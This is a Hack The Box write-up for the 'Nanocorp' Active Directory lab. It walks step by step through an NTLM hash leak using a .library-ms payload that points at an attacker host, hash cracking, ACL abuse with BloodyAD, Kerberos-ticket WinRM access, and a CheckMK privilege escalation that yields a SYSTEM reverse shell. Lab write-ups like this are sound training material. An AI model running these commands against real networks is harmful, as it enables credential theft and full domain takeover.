# Nanocorp — HTB (Hard, Windows / Active Directory)

> My notes on Nanocorp (Hack The Box). Hard AD box — lots of Kerberos friction, so the small details matter (clock skew, realm case, which auth method you use).

## TL;DR

- **Foothold (CVE-2025-24054):** upload a malicious `.library-ms` (zipped) on `hire.nanocorp.htb`. Windows resolves the UNC path inside it and authenticates over SMB, leaking a **NetNTLMv2** hash to Responder.
- **Crack:** `web_svc` hash cracks with `hashcat -m 5600` / rockyou → `dksehdgh712!@#`.
- **AD pivot (BloodHound):** `web_svc` has **AddSelf** on `IT_SUPPORT`; `IT_SUPPORT` has **ForceChangePassword** on `monitoring_svc`.
- **Shell:** force-change `monitoring_svc` password with BloodyAD, immediately grab a **Kerberos TGT** (`kinit`) and use it with Evil-WinRM over **SSL WinRM on 5986**. (Password auth fails and the lab resets the password.)
- **Privesc (CVE-2024-0670):** CheckMK MSI repair hijack from `C:\Windows\Temp`. Run the exploit as `web_svc` (not `monitoring_svc`) to catch a **SYSTEM** reverse shell.

## Target

| | |
|---|---|
| Name | Nanocorp |
| Domain | `nanocorp.htb` / `dc01.nanocorp.htb` |
| OS | Windows Server 2022 (Build 20348) |
| Difficulty | Hard (Active Directory) |
| Key ports | 53, 88 (Kerberos), 135/139/445, 389/3268 (LDAP), 5986 (WinRM SSL) |

Add to `/etc/hosts`:
```bash
echo "<TARGET_IP> nanocorp.htb dc01.nanocorp.htb hire.nanocorp.htb" | sudo tee -a /etc/hosts
```

## 1. Recon

```bash
nmap -sC -sV -A -oA nmap/scan <TARGET_IP>
```

Important takeaways:
- **5986/tcp WinRM over SSL** (non-default). Evil-WinRM needs `-S -P 5986` or it just times out.
- **Clock skew ~7h**. Kerberos only tolerates ~5 minutes — sync before doing anything ticket-related.
- SMB signing required; domain/DC confirmed as `nanocorp.htb` / `DC01`.

## 2. Web — file upload on hire.nanocorp.htb

`http://nanocorp.htb` leads to a job portal; the useful surface is `http://hire.nanocorp.htb` with a file upload. That's the entry point for CVE-2025-24054.

## 3. CVE-2025-24054 — .library-ms NTLM leak

Windows renders `.library-ms` (Library) files and follows the `<url>` inside a `searchConnectorDescription` to resolve an icon/location. If the URL is a UNC path, Windows authenticates over SMB with the current user's NTLMv2 hash. A fake SMB listener catches it.

**Start Responder first:**
```bash
sudo responder -I tun0
```

**Generate the payload** (Python PoC / Exploit-DB style) pointing at your tun0 IP:
```bash
python3 exploit.py --file resume --target <YOUR_TUN0_IP> --zip exploit.zip
```

The generated `.library-ms` contains roughly:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\<YOUR_IP>\shared</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

Upload `exploit.zip` on `hire.nanocorp.htb`, wait ~30–60s, and Responder captures:

```
[SMB] NTLMv2-SSP Username : NANOCORP\web_svc
[SMB] NTLMv2-SSP Hash     : web_svc::NANOCORP:...
```

## 4. Crack the NetNTLMv2

```bash
# save the full hash as one line
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

Result: `web_svc : dksehdgh712!@#`

Validate:
```bash
nxc smb nanocorp.htb -u web_svc -p 'dksehdgh712!@#'
# [+] nanocorp.htb\web_svc:dksehdgh712!@#
```

(RDP check fails — it's a service account; pivot through AD.)

## 5. AD enumeration / BloodHound

```bash
nxc ldap nanocorp.htb -u web_svc -p 'dksehdgh712!@#' --users
nxc ldap nanocorp.htb -u web_svc -p 'dksehdgh712!@#' --bloodhound --collection All --dns-server <TARGET_IP>
```

Users of interest: `web_svc`, `monitoring_svc` (recent password set). BloodHound shows the chain:

`web_svc --(AddSelf)--> IT_SUPPORT --(ForceChangePassword)--> monitoring_svc --(WinRM/PSRemote)--> DC01`

## 6. ACL abuse with BloodyAD (timing matters)

> **Gotcha:** after force-changing `monitoring_svc`, the lab resets its password on a failed WinRM auth attempt. Do `kinit` and export the TGT **immediately** after the password change. Don't try password-auth WinRM first.

**Add self to IT_SUPPORT:**
```bash
bloodyAD -d nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#' \
  --dc-ip <TARGET_IP> add groupMember 'IT_SUPPORT' 'WEB_SVC'
```

**Force-change monitoring_svc password:**
```bash
bloodyAD -d nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#' \
  --dc-ip <TARGET_IP> set password 'monitoring_svc' 'Pa$$word123!'
```

## 7. Kerberos TGT + Evil-WinRM (port 5986, SSL)

Generate a proper krb5.conf (or set `KRB5_CONFIG`):
```bash
nxc smb nanocorp.htb -u web_svc -p 'dksehdgh712!@#' --generate-krb5-file krb5.conf
sudo cp krb5.conf /etc/krb5.conf
```

Sync clock (critical, 5-minute Kerberos tolerance):
```bash
sudo ntpdate <TARGET_IP>
```

Get TGT and export it right away:
```bash
kinit monitoring_svc@NANOCORP.HTB      # password: Pa$$word123!
export KRB5CCNAME=/tmp/krb5cc_$(id -u)
klist
```

Shell (Kerberos ticket, not password):
```bash
evil-winrm -i dc01.nanocorp.htb -r NANOCORP.HTB -u monitoring_svc \
  -K /tmp/krb5cc_$(id -u) -S -P 5986
```

Grab user flag:
```powershell
type C:\Users\monitoring_svc\Desktop\user.txt
```

### Kerberos troubleshooting (the stuff that actually broke it)

| Symptom | Fix |
|---|---|
| `Clock skew too great` | `sudo ntpdate <DC_IP>` (box was ~7h off) |
| `Cannot contact KDC` | fix `/etc/hosts` + `krb5.conf` (KDC resolved by hostname) |
| `Preauthentication failed` | password wrong/reset; redo BloodyAD then kinit immediately |
| WinRM auth error / reset | don't use `-p`; use `-K` with a TGT; realm must be **UPPERCASE** |
| Connection timeout on WinRM | it's **5986 + SSL**: add `-S -P 5986` |

## 8. Privesc — CVE-2024-0670 (CheckMK MSI repair)

CheckMK's MSI repair process uses files from `C:\Windows\Temp` (writable by all users, but not listable). By dropping the exploit payload there and triggering the repair, you can hijack execution for SYSTEM.

**Important:** run this as `web_svc`, not `monitoring_svc` (monitoring_svc lacks the needed rights).

Get a `web_svc` WinRM session (password auth is fine for web_svc):
```bash
evil-winrm -i dc01.nanocorp.htb -r NANOCORP.HTB -u web_svc -p 'dksehdgh712!@#' -S -P 5986
```

Upload tools and start a listener:
```bash
# on kali
nc -lvnp 1111
```
```powershell
# in evil-winrm (web_svc)
upload RunasCs.exe
upload nc.exe
upload exploit.ps1
```

Trigger:
```powershell
.\RunasCs.exe web_svc "dksehdgh712!@#" "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\exploit.ps1"
```

Catch the shell:
```
PS C:\Windows\system32> whoami
nt authority\system
```

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

## Tools

nmap, Responder, hashcat, NetExec (nxc), BloodHound, bloodyAD, krb5-user (kinit/klist), Evil-WinRM, RunasCs, nc.

## Takeaways (for me)

- On AD boxes, read nmap carefully: **5986 SSL + clock skew** basically told the Kerberos story up front.
- The real trap here was the **password-reset race** after BloodyAD — ticket auth (`kinit` → `-K`) avoids it.
- CVE-2025-24054 is a clean reminder that "rendering a file" can be an auth leak via UNC.
- Always confirm *which* compromised principal actually has the rights for the privesc step (web_svc vs monitoring_svc).
